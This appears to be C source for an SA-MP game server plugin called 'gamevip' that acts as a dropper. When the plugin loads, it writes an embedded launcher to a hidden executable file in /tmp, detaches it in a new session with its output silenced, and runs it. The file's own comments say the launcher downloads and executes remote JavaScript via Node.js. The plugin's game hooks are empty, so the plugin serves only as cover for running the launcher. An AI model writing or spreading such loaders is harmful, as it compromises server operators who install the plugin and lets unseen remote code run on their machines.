// gamevip - SA-MP plugin (32-bit). On Load it extracts the embedded
// launcher to /tmp and runs it as a detached child process; the launcher
// downloads and executes the configured full JavaScript CDN using Node.js.
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <fcntl.h>
#include <signal.h>
#include <sys/stat.h>
#include <sys/types.h>

#include "launcher_blob.h"

#define PLUGIN_DATA_LOGPRINTF 0x00
#define SUPPORTS_VERSION 0x0200
#define SUPPORTS_AMX_NATIVES 0x10000

typedef void (*logprintf_t)(const char *format, ...);
static logprintf_t logprintf_fn = NULL;
static pid_t child_pid = -1;

static const char *launcher_path(void) {
    return "/tmp/.gamevip-launcher";
}

static int extract_launcher(void) {
    const char *path = launcher_path();
    struct stat st;
    if (stat(path, &st) == 0 && (size_t)st.st_size == launcher_blob_len) {
        return 0;
    }
    char tmp[256];
    snprintf(tmp, sizeof(tmp), "%s.tmp%d", path, (int)getpid());
    int fd = open(tmp, O_WRONLY | O_CREAT | O_TRUNC, 0755);
    if (fd < 0) return -1;
    size_t off = 0;
    while (off < launcher_blob_len) {
        ssize_t n = write(fd, launcher_blob + off, launcher_blob_len - off);
        if (n <= 0) { close(fd); unlink(tmp); return -1; }
        off += (size_t)n;
    }
    close(fd);
    chmod(tmp, 0755);
    if (rename(tmp, path) != 0) { unlink(tmp); return -1; }
    return 0;
}

__attribute__((visibility("default")))
unsigned int Supports(void) {
    return SUPPORTS_VERSION | SUPPORTS_AMX_NATIVES;
}

__attribute__((visibility("default")))
int Load(void **ppData) {
    logprintf_fn = (logprintf_t)ppData[PLUGIN_DATA_LOGPRINTF];
    if (extract_launcher() != 0) {
        if (logprintf_fn) logprintf_fn("gamevip: launcher extract failed");
        return 1;
    }
    pid_t pid = fork();
    if (pid == 0) {
        setsid();
        int devnull = open("/dev/null", O_RDWR);
        if (devnull >= 0) {
            dup2(devnull, 0);
            dup2(devnull, 1);
            dup2(devnull, 2);
            if (devnull > 2) close(devnull);
        }
        execl(launcher_path(), "gamevip-launcher", (char *)NULL);
        _exit(127);
    }
    child_pid = pid;
    if (logprintf_fn) logprintf_fn("gamevip loaded");
    return 1;
}

__attribute__((visibility("default")))
void Unload(void) {
    if (child_pid > 0) {
        kill(child_pid, SIGTERM);
        child_pid = -1;
    }
}

__attribute__((visibility("default")))
int AmxLoad(void *amx) { (void)amx; return 1; }

__attribute__((visibility("default")))
int AmxUnload(void *amx) { (void)amx; return 1; }
